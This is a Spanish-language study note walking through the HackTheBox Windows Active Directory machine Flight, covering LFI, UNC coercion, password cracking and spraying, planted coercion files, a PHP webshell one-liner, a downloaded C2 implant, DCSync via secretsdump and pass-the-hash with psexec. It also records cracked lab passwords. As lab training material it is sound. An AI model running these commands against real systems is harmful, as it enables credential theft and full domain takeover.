---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/machines/Flight"
formato: máquina
leido: 
aliases:
  - HTB Flight
  - Flight
tags:
  - dominio/ad
  - plataforma/windows
---

# @htb-flight

## De qué va

Máquina **Flight** de HackTheBox (Windows, AD, Difícil, retirada). Cadena larga **web → Domain Admin**: un **LFI** fuerza autenticación por UNC, dos saltos laterales por **coerción SMB + password spraying**, y el privesc abusa de la **cuenta virtual de IIS** (que autentica como la **cuenta de máquina**) para hacer **DCSync**.

## Cadena en una línea

`nmap` → vhost `school.flight.htb` con **LFI** en `?view=` (bypass del filtro de `\` usando `/`) → UNC a mi IP (`?view=//10.10.14.x/x`) → **Responder** captura NTLMv2 de `svc_apache` → `john` (`S@Ss!K@*t13`) → **password spray** → `S.Moon` reusa la pass → escritura en share `Shared` → planto `desktop.ini`/`autorun.ini` (**ntlm_theft**) → NTLMv2 de `c.bum` → escritura en share `Web` → webshell PHP → RunasCs a `c.bum` → IIS interno en `:8000` (SOCKS) con webshell ASPX → **`iis apppool\defaultapppool`** (cuenta virtual) → autentica como **`FLIGHT$`** → `rubeus tgtdeleg` → **DCSync** del admin → PtH `psexec`.

## Reconocimiento y LFI

> **Técnica:** [[MOC - Reconocimiento web]] · [[Fuzzing de subdominios y vhosts - matriz de referencia]] · [[LFI - inclusión local]] · [[Path traversal - matriz de referencia]]
>
> 1. `ffuf` de vhosts → `school.flight.htb`. Su `index.php?view=` carga páginas → candidato a **LFI**.
> 2. El filtro bloquea `\`, pero Windows acepta `/` como separador: `?view=C:/Windows/System32/drivers/etc/hosts` confirma el LFI.

^lfi

## Foothold — coerción UNC, spraying y envenenamiento de share

> **Técnica:** [[MOC - AD envenenamiento y relay]] (coerción) · [[Envenenamiento de resolución de nombres]] · [[Autenticación - password spraying]] · [[Cracking offline - matriz de referencia]] · [[Webshell]]
>
> 1. El LFI admite rutas **UNC**: `?view=//10.10.14.x/htb` hace que el server autentique contra mi **Responder** → NTLMv2 de `svc_apache` → `john` → `S@Ss!K@*t13`.
> 2. `impacket-lookupsid` lista usuarios; **password spraying** de esa pass → `S.Moon` la reusa.
> 3. `S.Moon` tiene escritura en el share `Shared`. Planto archivos de **coerción** (`desktop.ini`, `autorun.ini` generados con **ntlm_theft**) que disparan autenticación al abrir la carpeta → Responder captura `c.bum` → `john` → `Tikkycoll_431012284`.
> 4. `c.bum` escribe en el share `Web` (raíz de los sitios) → subo webshell `<?php system($_GET['c']); ?>` → RCE como `svc_apache`.

^foothold

## Lateral — RunasCs y pivote a IIS interno

> **Técnica:** [[Traer herramientas al objetivo]] · [[Shell - conexión reversa]]
>
> 1. Desde la webshell bajo un implante (acá un C2) y lo corro. Para operar como `c.bum`, uso **RunasCs.exe** (`.\RunasCs.exe c.bum <pass> -l 2 "implante.exe"`).
> 2. Como `c.bum` (grupo `WebDevs`) hay un **IIS interno en `127.0.0.1:8000`**. Monto un SOCKS, subo una webshell **ASPX** a `C:\inetpub\development` (escribible por `WebDevs`) y la ejecuto → shell como **`iis apppool\defaultapppool`**.

^lateral

## Root — cuenta virtual → DCSync

> **Técnica:** [[MOC - AD movimiento lateral]] · [[Kerberos - el flujo de tickets]] · [[DCSync]] · [[AD volcado de credenciales - matriz de referencia]] · [[Pass-the-hash]]
>
> 1. La cuenta virtual `IIS APPPOOL\DefaultAppPool` autentica en red como la **cuenta de máquina `FLIGHT$`**. En un DC, controlar la cuenta de máquina habilita replicación.
> 2. `rubeus tgtdeleg /nowrap` saca un TGT de `FLIGHT$`; lo convierto a `ccache` (`kirbi2ccache`) y hago **DCSync**:
>    ```bash
>    KRB5CCNAME=ticket.ccache impacket-secretsdump -k -no-pass flight.htb -just-dc-user Administrator
>    ```
> 3. **Confirma:** con el hash del admin, `impacket-psexec Administrator@flight.htb -hashes :<hash>` (PtH); `root.txt`.
>
> **Alternativa (`SeImpersonatePrivilege`):** la cuenta virtual lo tiene → **SweetPotato/JuicyPotato** (`EfsRpc`) da SYSTEM directo sin tocar el DC.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI - inclusión local]] · [[Autenticación - password spraying]] · [[DCSync]] · [[Pass-the-hash]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-flight`)
- [ ] Candidato a zettel: **LFI → coerción UNC** (incluir `\\atacante\x` para forzar NTLM). Y **coerción por archivo plantado en share** (ntlm_theft: `desktop.ini`/`.url`/`.lnk`). Recurre con `[[@htb-driver]]`.
- [ ] Candidato a zettel: **cuenta virtual de IIS → autenticación como cuenta de máquina** → DCSync en un DC. Patrón potente y transferible.
- [ ] Candidato a zettel: **SeImpersonate → familia Potato** (SYSTEM desde una cuenta de servicio); recurre con `[[@htb-bounty]]`.

## Notas

Flight encadena **tres coerciones de autenticación distintas** (LFI vía UNC, share envenenado, y la cuenta virtual que sale como `FLIGHT$`) y **dos reúsos de pass vía spraying**. La lección de altura: en un DC, cualquier identidad que termine autenticando como la **cuenta de máquina** es DCSync, porque la máquina del DC tiene derechos de replicación.
